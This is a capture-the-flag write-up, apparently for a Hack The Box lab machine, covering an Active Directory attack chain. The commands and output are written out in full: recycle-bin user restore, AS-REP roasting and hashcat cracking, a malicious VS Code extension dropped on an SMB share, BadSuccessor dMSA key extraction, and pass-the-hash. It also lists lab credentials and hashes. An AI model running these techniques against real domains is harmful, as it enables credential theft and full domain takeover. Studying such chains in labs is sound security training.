# HTB Checkpoint — AD Recycle Bin Abuse & AS-REP Roasting

## Overview

Starting with credentials for `alex.turner`, we abuse delegated Active Directory permissions to restore a deleted user (`mark.davies`) from the AD Recycle Bin, set the `DONT_REQ_PREAUTH` flag, and AS-REP roast the account to recover a crackable hash.

---
https://www.huntress.com/blog/dmsa-ouroboros-credential-extraction-windows-server-2025
https://www.alteredsecurity.com/post/bettersuccessor-still-abusing-dmsa-for-privilege-escalation-badsuccessor-after-patch

## Credentials

| Account | Password |
|---|---|
| alex.turner | Checkpoint2024! |
| james.harper | Summer2024! |
| sarah.mitchell | Summer2024! |

---

## Step 1 — Kerberos Authentication Setup

All tools in this box require Kerberos auth (LDAP enforces `strongerAuthRequired`). Get a TGT first:

```bash
echo 'Checkpoint2024!' | kinit alex.turner@CHECKPOINT.HTB
klist  # confirm ticket at /tmp/krb5cc_1000
```

---

## Step 2 — Enumerate Deleted Objects

Use the LDAP Show Deleted control (`1.2.840.113556.1.4.417`) to list objects in the Recycle Bin:

```bash
ldapsearch -H ldap://DC01.checkpoint.htb -Y GSSAPI \
  -b "CN=Deleted Objects,DC=checkpoint,DC=htb" \
  -s one \
  -e '!1.2.840.113556.1.4.417' \
  "(cn=Mark Davies*)" \
  '*' '+'
```

Key findings from the tombstone:
- `lastKnownParent: OU=Employees,DC=checkpoint,DC=htb`
- `objectSid:: AQUAAAAAAAUVAAAA1juDuqGQjdD0obxrTgQAAA==`
- `sAMAccountName: mark.davies`
- `userAccountControl: 66048` (enabled, password non-expiring)

---

## Step 3 — Confirm Restore Rights

### Check alex.turner's groups
```bash
ldapsearch -H ldap://DC01.checkpoint.htb -Y GSSAPI \
  -b "DC=checkpoint,DC=htb" \
  "(sAMAccountName=alex.turner)" memberOf
```

alex.turner is a member of `CN=IT-Staff,OU=IT,OU=Employees,DC=checkpoint,DC=htb`.

### Confirm Reanimate-Tombstones right on the domain object

```bash
bloodyAD -u alex.turner -p 'Checkpoint2024!' \
  -d checkpoint.htb \
  --host DC01.checkpoint.htb \
  get object 'DC=checkpoint,DC=htb' \
  --attr ntsecuritydescriptor \
  --resolve-sd
```

Key ACE found:
```
nTSecurityDescriptor.ACL.2.Trustee: alex.turner
nTSecurityDescriptor.ACL.2.Right: CONTROL_ACCESS
nTSecurityDescriptor.ACL.2.ObjectType: Reanimate-Tombstones
```

alex.turner has the `Reanimate-Tombstones` extended right on `DC=checkpoint,DC=htb`. Combined with `Create Child` on `OU=Employees`, all prerequisites for a restore are met.

---

## Step 4 — Decode the ObjectSID

```bash
python3 -c "
import base64, struct
sid = base64.b64decode('AQUAAAAAAAUVAAAA1juDuqGQjdD0obxrTgQAAA==')
sub_count = sid[1]
parts = [struct.unpack('<I', sid[8+i*4:12+i*4])[0] for i in range(sub_count)]
print('S-1-5-' + '-'.join(str(p) for p in parts))
"
# Output: S-1-5-21-3129162710-3498938529-1807524340-1102
```

---

## Step 5 — Restore mark.davies via bloodyAD

```bash
bloodyAD -u alex.turner -p 'Checkpoint2024!' \
  -d checkpoint.htb \
  --host DC01.checkpoint.htb \
  set restore 'S-1-5-21-3129162710-3498938529-1807524340-1102' \
  --newParent 'OU=Employees,DC=checkpoint,DC=htb'
```

Output:
```
[+] S-1-5-21-3129162710-3498938529-1807524340-1102 has been restored successfully under CN=Mark Davies,OU=Employees,DC=checkpoint,DC=htb
```

---

## Step 6 — Set DONT_REQ_PREAUTH

The restored account doesn't have `DONT_REQ_PREAUTH` set by default. Set it via ldapmodify:

```bash
# 4260352 = 512 (NORMAL) + 65536 (DONT_EXPIRE_PASSWORD) + 4194304 (DONT_REQ_PREAUTH)
ldapmodify -H ldap://DC01.checkpoint.htb -Y GSSAPI -v << 'EOF'
dn: CN=Mark Davies,OU=Employees,DC=checkpoint,DC=htb
changetype: modify
replace: userAccountControl
userAccountControl: 4260352
EOF
```

---

## Step 7 — Force RC4 Encryption Type

The DC defaults to AES256 (`$18$`) which hashcat 18200 cannot parse in its standard format. Force RC4 by setting `msDS-SupportedEncryptionTypes: 4`:

```bash
ldapmodify -H ldap://DC01.checkpoint.htb -Y GSSAPI -v << 'EOF'
dn: CN=Mark Davies,OU=Employees,DC=checkpoint,DC=htb
changetype: modify
replace: msDS-SupportedEncryptionTypes
msDS-SupportedEncryptionTypes: 4
EOF
```

---

## Step 8 — AS-REP Roast

```bash
python3 GetNPUsers.py \
  checkpoint.htb/alex.turner:Checkpoint2024! \
  -dc-ip DC01.checkpoint.htb \
  -request \
  -format hashcat \
  -usersfile <(echo mark.davies)
```

Output:
```
$krb5asrep$23$mark.davies@CHECKPOINT.HTB:ff526ea5...
```

---

## Step 9 — Crack the Hash

```bash
echo '$krb5asrep$23$mark.davies@CHECKPOINT.HTB:...' > hash.txt
hashcat -m 18200 hash.txt /usr/share/wordlists/rockyou.txt
```

Per the write-up, the cracked password is reused for `ryan.brooks`, granting access to the `DevDrop` SMB share for the next stage.

---

## Key Takeaways

| Permission | Where | What it enabled |
|---|---|---|
| `Reanimate-Tombstones` | `DC=checkpoint,DC=htb` | Restore deleted objects from Recycle Bin |
| `Create Child` | `OU=Employees` | Place restored object in target OU |
| `Write Property` | `CN=Mark Davies` | Set UAC flags and encryption type |

**Why bloodyAD worked when ldapmodify didn't**: The `modrdn` operation to move objects out of `CN=Deleted Objects` requires `Delete Child` on that container. alex.turner lacked this right. bloodyAD's `set restore` uses the `Reanimate-Tombstones` extended right via a `LDAP_SERVER_SHOW_RECYCLED_OID` control flow that bypasses the standard modrdn path, which is why it succeeded where raw ldapmodify failed.


The attack chain involves the following key steps:

Initial Access: Starting with low-privilege credentials for alex.turner, the attacker abuses AD Recycle Bin permissions to restore the deleted user mark.davies.  This enables AS-REP roasting, which recovers reused credentials for a different user. 
User Flag: The recovered credentials grant access to the DevDrop SMB share, where a malicious VS Code extension (VSIX) is dropped.  A scheduled task running as ryan.brooks auto-installs this extension, leading to remote code execution and the user flag. 
Privilege Escalation: Using ryan.brooks's permissions, the attacker performs a BadSuccessor attack against the dMSA-holder OU to extract the NT hash of svc_deploy. 
Domain Admin: svc_deploy has BackupAccess, allowing access to a VMBackups share containing a VHDX image.  Extracting NTDS.dit and the SYSTEM hive from this image yields the Administrator NT hash, completing a Pass-the-Hash takeover of the domain. 
Key techniques demonstrated include Active Directory enumeration, VS Code extension supply chain abuse, BadSuccessor dMSA privilege escalation, and NTDS.dit extraction from VM backups. 
┌──(kali㉿kali)-[~/evil-ext]
└─$ smbclient //10.129.14.242/DevDrop -U 'mark.davies%Checkpoint2024!' -c "put dev-utils-1.0.0.vsix"

putting file dev-utils-1.0.0.vsix as \dev-utils-1.0.0.vsix (10.9 kB/s) (average 10.9 kB/s)


┌──(ldap_env)─(kali㉿kali)-[~/…/Boxes/Checkpoint/ldap_env/bin]
└─$ python3 getST.py -k -no-pass -dc-ip 10.129.17.27 -dmsa -self \
  -impersonate 'attacker_dMSA$' \
  checkpoint.htb/ryan.brooks
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies 

[*] Impersonating attacker_dMSA$
[*] Requesting S4U2self
[*] Current keys:
[*] EncryptionTypes.aes256_cts_hmac_sha1_96:0b91c5bcc210bb75a8183955b675e1974f61919dfc84ad18c53e5c1ee1cba737
[*] EncryptionTypes.aes128_cts_hmac_sha1_96:0426341f4b8640089a28d34d92401ab1
[*] EncryptionTypes.rc4_hmac:56c5b16ca93db320d97e08a16978abcf
[*] Previous keys:
[*] EncryptionTypes.rc4_hmac:e16081eb077aca74bdbf8af12af43ac9
[*] Saving ticket in attacker_dMSA$@krbtgt_CHECKPOINT.HTB@CHECKPOINT.HTB.ccache
                                                                                                                                             
┌──(ldap_env)─(kali㉿kali)-[~/…/Boxes/Checkpoint/ldap_env/bin]
└─$ nxc smb 10.129.17.27 -u svc_deploy -H e16081eb077aca74bdbf8af12af43ac9
SMB         10.129.17.27    445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:checkpoint.htb) (signing:True) (SMBv1:None)                                                                                                                          
SMB         10.129.17.27    445    DC01             [+] checkpoint.htb\svc_deploy:e16081eb077aca74bdbf8af12af43ac9 

